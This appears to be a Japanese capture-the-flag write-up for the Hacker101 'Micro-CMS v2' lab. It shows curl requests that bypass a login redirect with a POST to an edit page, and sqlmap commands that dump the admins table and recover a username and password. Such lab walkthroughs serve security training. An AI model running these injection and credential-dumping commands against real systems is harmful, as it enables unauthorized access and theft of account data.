# Micro-CMS v2

#SQLi 脆弱性を突いてID/Passwordを盗み取る問題。
SQLiは #sqlmap を使って解析した。

## edit 画面

edit画面にアクセスすると、login画面にリダイレクトされる。
curlでedit画面をGETすると、その旨がわかりやすい。

```bash
┌──(kali㉿kali)-[~/hackeone/Micro-CMS_v2]
└─$ curl -v  -X GET http://35.227.24.107/88ff6b47f1/page/edit/2
Note: Unnecessary use of -X or --request, GET is already inferred.
*   Trying 35.227.24.107:80...
* Connected to 35.227.24.107 (35.227.24.107) port 80 (#0)
> GET /88ff6b47f1/page/edit/2 HTTP/1.1
> Host: 35.227.24.107
> User-Agent: curl/7.74.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 302 FOUND
< Server: nginx/1.14.0 (Ubuntu)
< Date: Sun, 06 Mar 2022 07:19:26 GMT
< Content-Type: text/html; charset=utf-8
< Content-Length: 219
< Location: http://35.227.24.107/88ff6b47f1/login
< Connection: keep-alive
< 
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>Redirecting...</title>
<h1>Redirecting...</h1>
* Connection #0 to host 35.227.24.107 left intact
<p>You should be redirected automatically to target URL: <a href="/login">/login</a>.  If not click the link.
```

edit画面にPOSTメソッドを送るとFlag0が取得できた。

```bash
┌──(kali㉿kali)-[~/hackeone/Micro-CMS_v2]
└─$ curl -v  -X POST http://35.227.24.107/88ff6b47f1/page/edit/2
*   Trying 35.227.24.107:80...
* Connected to 35.227.24.107 (35.227.24.107) port 80 (#0)
> POST /88ff6b47f1/page/edit/2 HTTP/1.1
> Host: 35.227.24.107
> User-Agent: curl/7.74.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 200 OK
< Server: nginx/1.14.0 (Ubuntu)
< Date: Sun, 06 Mar 2022 07:20:09 GMT
< Content-Type: text/html; charset=utf-8
< Content-Length: 76
< Connection: keep-alive
< 
* Connection #0 to host 35.227.24.107 left intact
^FLAG^XXXXXXX$FLAG$
```

## login画面

ユーザー/パスワードがわからない。

SQLiで攻撃できないsqlmapで調べる。

まずは、どんなテーブルがあるか見てみると、level2データベースにadminsテーブルがあることがわかった。
```bash
$ sqlmap --url http://35.227.24.107/1ad67d1019/login --data="username=aaa&password=bbb" --tables
...
Database: level2                                                 
[2 tables]                                                       
+----------------------------------------------------+           
| admins                                             |           
| pages                                              |           
+----------------------------------------------------+
...
```


level2データベースのadminsテーブルのカラム名を見てみる。
```bash
$ sqlmap --url http://35.227.24.107/1ad67d1019/login --data="username=aaa&password=bbb" -D level2 -T admins --columns

Database: level2
Table: admins
[3 columns]
+----------+--------------+
| Column   | Type         |
+----------+--------------+
| id       | int(11)      |
| password | varchar(256) |
| username | varchar(256) |
+----------+--------------+
```

```--dump```をつけてカラムを表示でき、username/passwordが取得できた。

```bash
$ sqlmap --url http://35.227.24.107/1ad67d1019/login --data="username=aaa&password=bbb" -D level2 -T admins --columns -C id,paddword,username --dump
Database: level2                                                                    
Table: admins                             
[1 entry]                                 
+----+----------+----------+                                                        
| id | password | username |                                                        
+----+----------+----------+    
| 1  | denis    | tomika   |    
+----+----------+----------+  
```

```--dump-all```をつけると、色々なログの中にFlag1があった。

```bash
$ sqlmap --url http://35.227.24.107/1ad67d1019/login --data="username=aaa&password=bbb" -D level2 -T admins --columns -C id,paddword,username --dump-all

^FLAG^XXXXXX$FLAG$
```

あとは、WEBのログイン画面から、上記username/passwordを使って入ると、FLAG2が表示されてゲームクリアとなった。